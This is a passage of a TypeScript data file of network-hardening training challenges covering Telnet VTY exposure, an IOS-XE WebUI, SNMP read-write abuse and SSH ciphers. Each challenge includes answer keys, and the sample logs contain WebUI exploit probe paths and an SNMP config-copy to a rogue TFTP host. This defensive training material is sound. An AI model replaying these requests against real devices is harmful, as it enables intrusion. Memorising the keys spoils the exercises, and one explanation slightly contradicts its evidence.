import type { AcademyServerChallengeDefinition } from '../types';

export const NETWORK_DEVICE_HARDENING_CHALLENGES: readonly AcademyServerChallengeDefinition[] = [
  {
    "challengeId": "ndh-01",
    "incidentId": "INC-ACA-NDH-01",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 1,
    "title": "Cleartext Telnet Enabled on Unfiltered VTY Management Lines",
    "difficulty": "Easy",
    "severity": "High",
    "environment": "Cisco IOS-XE Branch Router",
    "estimatedMinutes": 10,
    "tags": [
      "telnet",
      "vty",
      "access-class",
      "management-plane"
    ],
    "learningObjectives": [
      "Detect cleartext `transport input all` / `telnet` configurations on VTY lines",
      "Identify missing VTY inbound ACL restrictions (`access-class`)",
      "Enforce SSH-only management scoped to an authorized bastion ACL"
    ],
    "briefing": "External vulnerability scanning flagged cleartext Telnet logins exposed on branch router rtr-branch-04 (198.51.100.14). Management policy permits remote CLI exclusively over SSH from the NOC bastion subnet 10.99.2.0/24.",
    "objective": "Inspect the router VTY configuration and connection logs to identify the exposed protocol/port, external probing IP, and required IOS-XE VTY commands.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-branch-04 VTY & ACL Configuration",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-branch-04",
        "content": "ip access-list standard MGMT_BASTION\n 10 permit 10.99.2.0 0.0.0.255\n 20 deny any log\n!\nline vty 0 15\n transport input all\n login local"
      },
      {
        "id": "ev-2",
        "label": "rtr-branch-04 VTY Login Audit Log",
        "category": "Device Logs",
        "formatHint": "syslog",
        "sourceDevice": "rtr-branch-04",
        "timezone": "UTC",
        "content": "2026-12-10T06:14:21Z rtr-branch-04 %SEC_LOGIN-4-LOGIN_FAILED: Login failed [user: admin] [Source: 203.0.113.33] [localport: 23]\n2026-12-10T06:14:25Z rtr-branch-04 %SEC_LOGIN-4-LOGIN_FAILED: Login failed [user: cisco] [Source: 203.0.113.33] [localport: 23]"
      }
    ],
    "topology": null,
    "hints": [
      "Check `line vty 0 15` in ev-1: `transport input all` enables both Telnet and SSH, and `access-class` is missing.",
      "Confirm `localport: 23` and Source `203.0.113.33` in ev-2.",
      "Apply `transport input ssh` and `access-class MGMT_BASTION in` under `line vty 0 15`."
    ],
    "investigationFields": [
      {
        "id": "exposed_service",
        "label": "Exposed Cleartext Management Protocol & Port",
        "prompt": "Which cleartext management protocol and port were probed in the VTY login audit log?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "proto-tcp-23",
            "label": "tcp/23 (Telnet)"
          },
          {
            "id": "proto-tcp-22",
            "label": "tcp/22 (SSH)"
          },
          {
            "id": "proto-tcp-80",
            "label": "tcp/80 (HTTP)"
          },
          {
            "id": "proto-udp-161",
            "label": "udp/161 (SNMP)"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "scanner_ip",
        "label": "External Probing IP Address",
        "prompt": "Identify the external IP address probing the exposed legacy VTY management service.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "scan-203-0-113-33",
            "label": "203.0.113.33"
          },
          {
            "id": "scan-10-99-2-0",
            "label": "10.99.2.10"
          },
          {
            "id": "scan-198-51-100-61",
            "label": "198.51.100.61"
          },
          {
            "id": "scan-192-0-2-10",
            "label": "192.0.2.10"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "vty_transport_fix",
        "label": "SSH-Only VTY Transport Command",
        "prompt": "Select the IOS-XE line VTY command to allow only SSH and disable legacy cleartext remote access.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "cmd-transport-ssh",
            "label": "transport input ssh"
          },
          {
            "id": "cmd-transport-all",
            "label": "transport input all"
          },
          {
            "id": "cmd-transport-telnet",
            "label": "transport input telnet"
          },
          {
            "id": "cmd-transport-out-ssh",
            "label": "transport output ssh"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "vty_acl_fix",
        "label": "VTY ACL Restriction Command",
        "prompt": "Select the `line vty 0 15` command to enforce the existing `MGMT_BASTION` ACL inbound.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "cmd-access-class-in",
            "label": "access-class MGMT_BASTION in"
          },
          {
            "id": "cmd-access-group-in",
            "label": "ip access-group MGMT_BASTION in"
          },
          {
            "id": "cmd-access-class-out",
            "label": "access-class MGMT_BASTION out"
          },
          {
            "id": "cmd-no-access-class",
            "label": "no access-class MGMT_BASTION in"
          }
        ],
        "expectedSelectionCount": 1
      }
    ],
    "gradingRules": [
      {
        "fieldId": "exposed_service",
        "canonicalAnswer": "proto-tcp-23",
        "optionExplanations": {
          "proto-tcp-23": "The VTY audit log shows inbound cleartext Telnet probes arriving on `tcp/23` because `transport input telnet ssh` was permitted.",
          "proto-tcp-22": "SSH (`tcp/22`) is encrypted and was not the cleartext service probed in the audit log.",
          "proto-tcp-80": "No HTTP WebUI probes appear on `rtr-branch-04` in this incident.",
          "proto-udp-161": "SNMP (`udp/161`) is not a VTY interactive login transport."
        },
        "missedGuidance": "Review ev-2 and specify both the transport protocol and port number (e.g., tcp/<port> or udp/<port>)."
      },
      {
        "fieldId": "scanner_ip",
        "canonicalAnswer": "scan-203-0-113-33",
        "optionExplanations": {
          "scan-203-0-113-33": "The VTY login audit log directly attributes the unauthorized Telnet probes to external IP `203.0.113.33`.",
          "scan-10-99-2-0": "`10.99.2.0/24` is the authorized internal bastion subnet defined in `MGMT_BASTION`, not the external scanner.",
          "scan-198-51-100-61": "`198.51.100.61` does not appear in `rtr-branch-04` logs.",
          "scan-192-0-2-10": "`192.0.2.10` does not appear in the VTY audit log."
        },
        "missedGuidance": "Read `[Source: ...]` in ev-2."
      },
      {
        "fieldId": "vty_transport_fix",
        "canonicalAnswer": "cmd-transport-ssh",
        "optionExplanations": {
          "cmd-transport-ssh": "`transport input ssh` restricts inbound VTY sessions exclusively to encrypted SSH and immediately disables Telnet.",
          "cmd-transport-all": "`transport input all` permits Telnet and other legacy protocols inbound on VTY lines.",
          "cmd-transport-telnet": "`transport input telnet` restricts VTY exclusively to cleartext Telnet, making exposure worse.",
          "cmd-transport-out-ssh": "`transport output ssh` only controls outbound connections initiated from the router, not inbound VTY access."
        },
        "missedGuidance": "Re-examine the evidence artifacts to determine the exact vendor configuration directive required to safely remediate this condition."
      },
      {
        "fieldId": "vty_acl_fix",
        "canonicalAnswer": "cmd-access-class-in",
        "optionExplanations": {
          "cmd-access-class-in": "IOS-XE applies ACLs to VTY lines using `access-class <name> in`, restricting incoming management sessions to `10.99.2.0/24`.",
          "cmd-access-group-in": "`ip access-group` is an interface command, not valid syntax for `line vty` filtering.",
          "cmd-access-class-out": "Applying the ACL `out` filters outbound connections rather than blocking external inbound scans.",
          "cmd-no-access-class": "Using `no access-class` removes inbound VTY filtering instead of enforcing `MGMT_BASTION`."
        },
        "missedGuidance": "Re-examine the evidence artifacts to determine the exact vendor configuration directive required to safely remediate this condition."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "exposed_service": "proto-tcp-23",
        "scanner_ip": "scan-203-0-113-33",
        "vty_transport_fix": "cmd-transport-ssh",
        "vty_acl_fix": "cmd-access-class-in"
      },
      "incidentSummary": "rtr-branch-04 had `transport input all` and lacked `access-class MGMT_BASTION in` on `line vty 0 15`, exposing cleartext Telnet (tcp/23) to external scanner 203.0.113.33.",
      "rootCause": "Although `ip access-list standard MGMT_BASTION` existed in configuration, it was never bound to VTY lines, and default/all transport allowed Telnet alongside SSH.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "rtr-branch-04 VTY Config",
          "finding": "VTY uses `transport input all` and omits `access-class MGMT_BASTION in`.",
          "supportsConclusion": "Leaves Telnet reachable from untrusted interfaces."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "VTY Audit Log",
          "finding": "203.0.113.33 attempted logins on localport 23.",
          "supportsConclusion": "Confirms active Telnet probing."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect `line vty 0 15` (ev-1) for `transport input all` and unused ACL `MGMT_BASTION`.",
        "Verify `localport: 23` login failures from 203.0.113.33 (ev-2).",
        "Apply `transport input ssh` and `access-class MGMT_BASTION in`."
      ],
      "containmentSteps": [
        "Apply `transport input ssh` and `access-class MGMT_BASTION in` under `line vty 0 15`."
      ],
      "remediationSteps": [
        "Set `ip ssh version 2` and enforce VTY access-class across all routers."
      ],
      "verificationSteps": [
        "Run `show line vty 0 15` and verify external telnet probes to tcp/23 refuse connection."
      ],
      "keyTakeaways": [
        "Always pair `transport input ssh` with an explicit `access-class` on all VTY lines."
      ],
      "mitreTechniques": [
        "T1021 - Remote Services",
        "T1110 - Brute Force"
      ],
      "references": [
        {
          "title": "CIS Cisco IOS Benchmark — VTY Line Restrictions",
          "identifier": "CIS-IOS-VTY"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ndh-02",
    "incidentId": "INC-ACA-NDH-02",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 2,
    "title": "Exposed Cisco IOS-XE HTTP Management Web UI on WAN Interface",
    "difficulty": "Easy",
    "severity": "Critical",
    "environment": "Cisco IOS-XE Edge Router WebUI",
    "estimatedMinutes": 10,
    "tags": [
      "http-server",
      "webui",
      "ios-xe",
      "attack-surface"
    ],
    "learningObjectives": [
      "Detect unhardened `ip http server` / `ip http secure-server` management planes",
      "Spot active WebUI scanning from untrusted external IPs",
      "Disable unnecessary HTTP management daemons or strictly apply `ip http access-class`"
    ],
    "briefing": "Threat monitoring flagged repeated HTTP `/webui/` exploit probes against WAN router rtr-edge-02 (192.0.2.10). Management does not authorize web GUI administration on edge routers.",
    "objective": "Inspect the router HTTP configuration and web access logs to pinpoint the exposed management service and provide the exact disabling commands.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-edge-02 HTTP Management Config",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-edge-02",
        "content": "ip http server\nip http secure-server\nip http authentication local"
      },
      {
        "id": "ev-2",
        "label": "rtr-edge-02 HTTP Server Access Log",
        "category": "Device Logs",
        "formatHint": "syslog",
        "sourceDevice": "rtr-edge-02",
        "timezone": "UTC",
        "content": "2026-12-10T07:05:11Z rtr-edge-02 HTTP_ACCESS: 198.51.100.61 -> 192.0.2.10:80 POST /webui/logoutconfirm.html?logon_hash=1 HTTP/1.1 200 OK\n2026-12-10T07:05:14Z rtr-edge-02 HTTP_ACCESS: 198.51.100.61 -> 192.0.2.10:80 GET /%2577ebui_wsma_http HTTP/1.1 404"
      }
    ],
    "topology": null,
    "hints": [
      "Look at `ip http server` and `ip http secure-server` in ev-1.",
      "Because neither service is needed and no `ip http access-class` exists, external IP 198.51.100.61 reached tcp/80 directly.",
      "Disable both HTTP daemons with `no ip http server` and `no ip http secure-server`."
    ],
    "investigationFields": [
      {
        "id": "probed_service",
        "label": "Probed Plaintext WebUI Port & Protocol",
        "prompt": "Which protocol and port received the `/webui/` HTTP POST probe in the HTTP access log?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "port-tcp-80",
            "label": "tcp/80"
          },
          {
            "id": "port-tcp-443",
            "label": "tcp/443"
          },
          {
            "id": "port-tcp-22",
            "label": "tcp/22"
          },
          {
            "id": "port-tcp-8080",
            "label": "tcp/8080"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "probing_ip",
        "label": "External Probing IP Address",
        "prompt": "Identify the external IP sending WebUI exploit probes.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "probe-198-51-100-61",
            "label": "198.51.100.61"
          },
          {
            "id": "probe-192-0-2-10",
            "label": "192.0.2.10"
          },
          {
            "id": "probe-203-0-113-33",
            "label": "203.0.113.33"
          },
          {
            "id": "probe-10-10-6-20",
            "label": "10.10.6.20"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "disable_http_cmd",
        "label": "IOS-XE Command to Disable Plaintext HTTP Server",
        "prompt": "Select the IOS-XE command to turn off the unencrypted HTTP management server.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "cmd-no-ip-http",
            "label": "no ip http server"
          },
          {
            "id": "cmd-ip-http-auth",
            "label": "ip http authentication local"
          },
          {
            "id": "cmd-no-ip-ssh",
            "label": "no ip ssh server"
          },
          {
            "id": "cmd-http-timeout",
            "label": "ip http timeout-policy idle 60 life 120 requests 5"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "hardening_steps",
        "label": "Complete WebUI Hardening Actions",
        "prompt": "Select all required follow-up actions.",
        "type": "multi_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "disable_https_too",
            "label": "Also run `no ip http secure-server` since WebUI is unauthorized on edge routers"
          },
          {
            "id": "inspect_local_users",
            "label": "Audit local usernames/configs on rtr-edge-02 for signs of WebUI privilege exploit compromise"
          },
          {
            "id": "leave_https_open",
            "label": "Keep ip http secure-server exposed globally without ACLs"
          },
          {
            "id": "enable_telnet_fallback",
            "label": "Enable Telnet on WAN interfaces as a backup to WebUI"
          }
        ],
        "expectedSelectionCount": 2
      }
    ],
    "gradingRules": [
      {
        "fieldId": "probed_service",
        "canonicalAnswer": "port-tcp-80",
        "optionExplanations": {
          "port-tcp-80": "The HTTP server access log shows the `/webui/` POST exploit probe hitting `192.0.2.10:80` over plaintext TCP/80.",
          "port-tcp-443": "Although HTTPS is also enabled and should be disabled, the logged `/webui/` probe targeted plaintext port 80.",
          "port-tcp-22": "SSH (`tcp/22`) is not the WebUI HTTP server port.",
          "port-tcp-8080": "Port 8080 is neither configured nor probed on `rtr-edge-02`."
        },
        "missedGuidance": "Review ev-2 and specify both the transport protocol and port number (e.g., tcp/<port> or udp/<port>)."
      },
      {
        "fieldId": "probing_ip",
        "canonicalAnswer": "probe-198-51-100-61",
        "optionExplanations": {
          "probe-198-51-100-61": "The HTTP access log records `198.51.100.61` issuing the POST probe against `/webui/`.",
          "probe-192-0-2-10": "`192.0.2.10` is the router WAN destination IP receiving the probe, not the sender.",
          "probe-203-0-113-33": "`203.0.113.33` does not appear in the `rtr-edge-02` access log.",
          "probe-10-10-6-20": "`10.10.6.20` is an internal address not present in the WAN HTTP log."
        },
        "missedGuidance": "Read the client IP in ev-2."
      },
      {
        "fieldId": "disable_http_cmd",
        "canonicalAnswer": "cmd-no-ip-http",
        "optionExplanations": {
          "cmd-no-ip-http": "`no ip http server` disables the plaintext TCP/80 HTTP WebUI listener on IOS-XE.",
          "cmd-ip-http-auth": "Changing HTTP authentication leaves the exposed WebUI daemon running on WAN interfaces.",
          "cmd-no-ip-ssh": "Disabling SSH removes encrypted CLI management instead of turning off HTTP.",
          "cmd-http-timeout": "Tuning HTTP timeouts leaves the unencrypted WebUI server active and reachable."
        },
        "missedGuidance": "Re-examine the evidence artifacts to determine the exact vendor configuration directive required to safely remediate this condition."
      },
      {
        "fieldId": "hardening_steps",
        "canonicalAnswer": [
          "disable_https_too",
          "inspect_local_users"
        ],
        "optionExplanations": {
          "disable_https_too": "IOS-XE WebUI vulnerabilities affect both HTTP and HTTPS listeners, so `no ip http secure-server` is equally mandatory.",
          "inspect_local_users": "WebUI exploits frequently create rogue privilege-15 local accounts, requiring an immediate user and config audit.",
          "leave_https_open": "Leaving HTTPS WebUI globally exposed on a WAN router preserves the same WebUI attack surface.",
          "enable_telnet_fallback": "Enabling cleartext Telnet on WAN interfaces introduces severe credential exposure."
        },
        "missedGuidance": "Disable HTTPS WebUI too and audit device integrity given CVE-2023-20198-style probes."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "probed_service": "port-tcp-80",
        "probing_ip": "probe-198-51-100-61",
        "disable_http_cmd": "cmd-no-ip-http",
        "hardening_steps": [
          "disable_https_too",
          "inspect_local_users"
        ]
      },
      "incidentSummary": "Both `ip http server` (tcp/80) and `ip http secure-server` (tcp/443) were enabled without an ACL on rtr-edge-02, allowing 198.51.100.61 to hit known IOS-XE WebUI endpoints (`200 OK`).",
      "rootCause": "Leaving unnecessary management web servers enabled on internet-facing routers exposes critical attack surface to unauthenticated WebUI exploits.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "rtr-edge-02 HTTP Config",
          "finding": "HTTP and HTTPS servers enabled with no `ip http access-class`.",
          "supportsConclusion": "Exposes WebUI directly on WAN."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "HTTP Server Access Log",
          "finding": "198.51.100.61 received 200 OK on `/webui/logoutconfirm.html`.",
          "supportsConclusion": "Indicates active exploitation attempt."
        }
      ],
      "stepByStepWalkthrough": [
        "Confirm unauthorized WebUI daemons in ev-1.",
        "Note the 200 OK response to `/webui/logoutconfirm.html` from 198.51.100.61 (ev-2).",
        "Disable both HTTP and HTTPS servers and check for unauthorized accounts or implants."
      ],
      "containmentSteps": [
        "Run `no ip http server` and `no ip http secure-server` on rtr-edge-02 immediately.",
        "Check `show running-config` and IOS-XE image integrity for persistence since `200 OK` was observed."
      ],
      "remediationSteps": [
        "Disable HTTP/HTTPS WebUI fleet-wide where CLI/SSH/NETCONF suffices; otherwise enforce `ip http access-class`."
      ],
      "verificationSteps": [
        "Confirm `show ip sockets` no longer shows listeners on port 80 or 443."
      ],
      "keyTakeaways": [
        "Disable unused IOS-XE `ip http server` and `ip http secure-server` services per CIS benchmark.",
        "Treat 200 OK responses on `/webui/` probes as a potential compromise requiring config audit."
      ],
      "mitreTechniques": [
        "T1190 - Exploit Public-Facing Application"
      ],
      "references": [
        {
          "title": "Cisco IOS-XE Web UI Hardening Advisory (CVE-2023-20198 Guidance)",
          "identifier": "CISCO-IOSXE-WEBUI"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ndh-03",
    "incidentId": "INC-ACA-NDH-03",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 3,
    "title": "SNMPv2c Read-Write Community Permitting Remote Config Exfiltration",
    "difficulty": "Easy",
    "severity": "Critical",
    "environment": "Campus Distribution Switch (SNMPv2c)",
    "estimatedMinutes": 10,
    "tags": [
      "snmpv2c",
      "snmp-rw",
      "snmpv3",
      "config-theft"
    ],
    "learningObjectives": [
      "Recognize the extreme risk of SNMPv2c Read-Write (RW) communities without ACLs",
      "Detect SNMP ConfigCopy MIB (`ccCopy`) abuse pushing running-config over TFTP",
      "Upgrade to SNMPv3 `authPriv` with explicit NMS ACL restrictions"
    ],
    "briefing": "SIEM correlated an unexpected TFTP config upload from distribution switch sw-dist-03 (10.22.1.5) to an unauthorized workstation immediately after unexpected SNMP write activity.",
    "objective": "Review the SNMP configuration, SNMP audit log, and TFTP transfer alert to pinpoint the abused community string, offending host IP, and required SNMP hardening controls.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "sw-dist-03 SNMP Configuration",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "sw-dist-03",
        "content": "snmp-server community corpNetMonitor RO 10\nsnmp-server community rw_ops26 RW\naccess-list 10 permit 10.10.6.20"
      },
      {
        "id": "ev-2",
        "label": "sw-dist-03 SNMP Set Request Log",
        "category": "Device Logs",
        "formatHint": "syslog",
        "sourceDevice": "sw-dist-03",
        "timezone": "UTC",
        "content": "2026-12-10T11:44:12Z sw-dist-03 %SNMP-5-CONFIG_SET: Community \"rw_ops26\" SetRequest CISCO-CONFIG-COPY-MIB::ccCopyEntry from 10.22.14.90:51402 -> dst 10.22.1.5:161 (UDP) -> tftp://10.22.14.90/running-config"
      },
      {
        "id": "ev-3",
        "label": "NMS Inventory Standard",
        "category": "Architecture Standard",
        "formatHint": "text",
        "sourceDevice": "nms-01",
        "content": "Authorized Network Management Server IP: 10.10.6.20/32.\nSNMP Read-Write (`RW`) communities are strictly prohibited; SNMPv3 `authPriv` is mandatory."
      }
    ],
    "topology": null,
    "hints": [
      "Inspect the SNMP community definitions in ev-1 to spot which one lacks an ACL and permits write access (`RW`).",
      "In ev-2, host 10.22.14.90 invoked `CISCO-CONFIG-COPY-MIB` to copy `running-config` to itself via TFTP.",
      "Remove the RW community (`no snmp-server community rw_ops26`) and deploy SNMPv3 `authPriv` scoped to 10.10.6.20."
    ],
    "investigationFields": [
      {
        "id": "abused_community",
        "label": "Abused SNMP Read-Write Community Name",
        "prompt": "Select the SNMPv2c RW community string abused to trigger the config copy.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "comm-rw-ops26",
            "label": "rw_ops26"
          },
          {
            "id": "comm-ro-nms",
            "label": "ro_nms_mon"
          },
          {
            "id": "comm-public",
            "label": "public"
          },
          {
            "id": "comm-private",
            "label": "private"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "offending_ip",
        "label": "Unauthorized Host Triggering SNMP Config Copy",
        "prompt": "Identify the workstation IP that issued the SetRequest and pulled running-config.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ip-10-22-14-90",
            "label": "10.22.14.90"
          },
          {
            "id": "ip-10-10-6-20",
            "label": "10.10.6.20"
          },
          {
            "id": "ip-10-22-1-5",
            "label": "10.22.1.5"
          },
          {
            "id": "ip-10-10-6-1",
            "label": "10.10.6.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "snmp_port",
        "label": "Abused SNMP Agent Protocol & Port",
        "prompt": "Select the transport protocol and port of the SNMP agent.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "snmp-udp-161",
            "label": "udp/161"
          },
          {
            "id": "snmp-udp-162",
            "label": "udp/162"
          },
          {
            "id": "snmp-tcp-22",
            "label": "tcp/22"
          },
          {
            "id": "snmp-udp-514",
            "label": "udp/514"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "remediation_actions",
        "label": "Required SNMP Hardening Steps",
        "prompt": "Select all required actions per the NMS standard.",
        "type": "multi_select",
        "weight": 30,
        "required": true,
        "options": [
          {
            "id": "remove_rw_comm",
            "label": "Remove the exposed Read-Write SNMP community string (and deprecate SNMPv2c)"
          },
          {
            "id": "deploy_snmpv3_acl",
            "label": "Configure SNMPv3 authPriv (SHA-256 + AES) restricted by ACL 10 (10.10.6.20)"
          },
          {
            "id": "rotate_config_secrets",
            "label": "Rotate any keys/passwords exposed in the exfiltrated running-config"
          },
          {
            "id": "attach_acl_keep_rw",
            "label": "Keep SNMPv2c RW community active globally for quick troubleshooting"
          },
          {
            "id": "switch_to_snmpv1",
            "label": "Downgrade from SNMPv2c to SNMPv1 to disable bulk requests"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "abused_community",
        "canonicalAnswer": "comm-rw-ops26",
        "optionExplanations": {
          "comm-rw-ops26": "The switch SNMP config and SetRequest log show the unrestricted read-write community `rw_ops26` was used to initiate the config copy.",
          "comm-ro-nms": "A read-only community cannot execute SNMP SetRequests to trigger a running-config copy.",
          "comm-public": "`public` is not the RW community string configured on `sw-dist-03`.",
          "comm-private": "`private` is not configured in `sw-dist-03` SNMP config."
        },
        "missedGuidance": "Read the `RW` community name in ev-1 and ev-2."
      },
      {
        "fieldId": "offending_ip",
        "canonicalAnswer": "ip-10-22-14-90",
        "optionExplanations": {
          "ip-10-22-14-90": "The SNMP SetRequest log directly identifies unauthorized workstation `10.22.14.90` triggering the config exfiltration.",
          "ip-10-10-6-20": "`10.10.6.20` is the authorized NMS poller listed in the NMS Inventory Standard.",
          "ip-10-22-1-5": "`10.22.1.5` is the switch interface address, not the offending workstation.",
          "ip-10-10-6-1": "`10.10.6.1` does not appear in the SNMP SetRequest log."
        },
        "missedGuidance": "Read the SetRequest source IP in ev-2."
      },
      {
        "fieldId": "snmp_port",
        "canonicalAnswer": "snmp-udp-161",
        "optionExplanations": {
          "snmp-udp-161": "The SNMP agent listens for Get/Set requests on `udp/161`, matching the logged SetRequest destination.",
          "snmp-udp-162": "UDP/162 is used by NMS receivers for outbound SNMP Traps/Informs, not inbound agent SetRequests.",
          "snmp-tcp-22": "TCP/22 is SSH, not SNMP.",
          "snmp-udp-514": "UDP/514 is Syslog, not SNMP."
        },
        "missedGuidance": "Re-examine the evidence artifacts and specify both the transport protocol and port number (e.g., tcp/<port> or udp/<port>)."
      },
      {
        "fieldId": "remediation_actions",
        "canonicalAnswer": [
          "remove_rw_comm",
          "deploy_snmpv3_acl",
          "rotate_config_secrets"
        ],
        "optionExplanations": {
          "remove_rw_comm": "Deleting `rw_ops26` and deprecating cleartext SNMPv2c immediately closes the write/exfiltration path.",
          "deploy_snmpv3_acl": "SNMPv3 `authPriv` with ACL 10 enforces strong authentication, encryption, and source restriction to `10.10.6.20`.",
          "rotate_config_secrets": "Because the running configuration was copied to `10.22.14.90`, any embedded secrets must be rotated.",
          "attach_acl_keep_rw": "Keeping a global RW SNMPv2c community violates the NMS standard and leaves plaintext write access open.",
          "switch_to_snmpv1": "SNMPv1 is also cleartext and even weaker than SNMPv2c."
        },
        "missedGuidance": "Delete rw_ops26, move to ACL-protected SNMPv3 authPriv, and rotate exposed running-config credentials."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "abused_community": "comm-rw-ops26",
        "offending_ip": "ip-10-22-14-90",
        "snmp_port": "snmp-udp-161",
        "remediation_actions": [
          "remove_rw_comm",
          "deploy_snmpv3_acl",
          "rotate_config_secrets"
        ]
      },
      "incidentSummary": "Unfiltered SNMPv2c Read-Write community `rw_ops26` allowed host 10.22.14.90 to send an SNMP `SetRequest` via CISCO-CONFIG-COPY-MIB and exfiltrate sw-dist-03’s running-config via TFTP.",
      "rootCause": "SNMPv2c transmits communities in cleartext and `rw_ops26` lacked an access-list restriction while granting full MIB write permissions.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "sw-dist-03 SNMP Config",
          "finding": "`snmp-server community rw_ops26 RW` has no ACL attached.",
          "supportsConclusion": "Allows any reachable host to mutate switch state via SNMP."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "SNMP SetRequest Log",
          "finding": "10.22.14.90 triggered ccCopyEntry to dump running-config.",
          "supportsConclusion": "Proves active config exfiltration."
        }
      ],
      "stepByStepWalkthrough": [
        "Spot un-ACL’d `RW` community `rw_ops26` in ev-1.",
        "Correlate `ccCopyEntry` SetRequest from 10.22.14.90 in ev-2.",
        "Remove SNMPv2c RW/RO communities, deploy SNMPv3 `authPriv` bound to 10.10.6.20, and rotate leaked credentials."
      ],
      "containmentSteps": [
        "Execute `no snmp-server community rw_ops26` immediately and isolate 10.22.14.90."
      ],
      "remediationSteps": [
        "Remove all SNMPv1/v2c communities and configure `snmp-server group ... v3 priv access 10`.",
        "Rotate local secrets, TACACS/RADIUS keys, and SNMP credentials present in running-config."
      ],
      "verificationSteps": [
        "Run `show snmp community` to verify no v2c RW strings remain, and test SNMPv3 polling from 10.10.6.20."
      ],
      "keyTakeaways": [
        "SNMP Read-Write is equivalent to full administrative device access—treat it like root SSH.",
        "Upgrade from cleartext SNMPv2c to encrypted/authenticated SNMPv3 `authPriv`."
      ],
      "mitreTechniques": [
        "T1602.001 - Data from Configuration Repository: SNMP MIB Dump"
      ],
      "references": [
        {
          "title": "RFC 3414 / CIS Cisco IOS Benchmark — SNMPv3 authPriv",
          "identifier": "CIS-IOS-SNMP"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ndh-04",
    "incidentId": "INC-ACA-NDH-04",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 4,
    "title": "Deprecated SSHv1 / Weak Cipher Suite & Missing VTY Crypto Policy",
    "difficulty": "Medium",
    "severity": "Medium",
    "environment": "Core Distribution Router (SSH Daemon Hardening)",
    "estimatedMinutes": 15,
    "tags": [
      "sshv2",
      "crypto-ciphers",
      "hmac-sha1",
      "vty-hardening"
    ],
    "learningObjectives": [
      "Audit Cisco IOS-XE `ip ssh` version, RSA modulus size, and permitted encryption/MAC algorithms",
      "Identify SSHv1 (`1.99` compatibility) and weak CBC / HMAC-SHA1 exposure in packet negotiation",
      "Enforce SSHv2 with AES-GCM/CTR, strong DH groups, and SHA-2 MACs"
    ],
    "briefing": "A cryptographic compliance scan of core router rtr-core-04 flagged non-compliant SSH negotiation permitting protocol downgrade to SSHv1 and Terrapin-susceptible/weak CBC ciphers.",
    "objective": "Analyze the router SSH configuration, scan transcript, and corporate crypto standard to pinpoint all weak SSH parameters and select compliant hardening commands.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-core-04 SSH Global Configuration",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-core-04",
        "content": "ip domain name corp.internal\nip ssh time-out 120\nip ssh authentication-retries 5\n! ip ssh version 2 is NOT set (router runs SSH 1.99 fallback)\nip ssh server algorithm encryption aes128-cbc 3des-cbc\nip ssh server algorithm mac hmac-sha1 hmac-md5"
      },
      {
        "id": "ev-2",
        "label": "show ip ssh Output",
        "category": "Device Telemetry",
        "formatHint": "text",
        "sourceDevice": "rtr-core-04",
        "content": "SSH Enabled - version 1.99\nAuthentication timeout: 120 secs; Authentication retries: 5\nMinimum expected Diffie Hellman key size : 1024 bits\nServer encryption algorithms: aes128-cbc, 3des-cbc\nServer MAC algorithms: hmac-sha1, hmac-md5"
      },
      {
        "id": "ev-3",
        "label": "Security Scanner Handshake Log (10.99.2.30 -> 10.99.0.14:22)",
        "category": "Scanner Output",
        "formatHint": "syslog",
        "sourceDevice": "nessus-01",
        "timezone": "UTC",
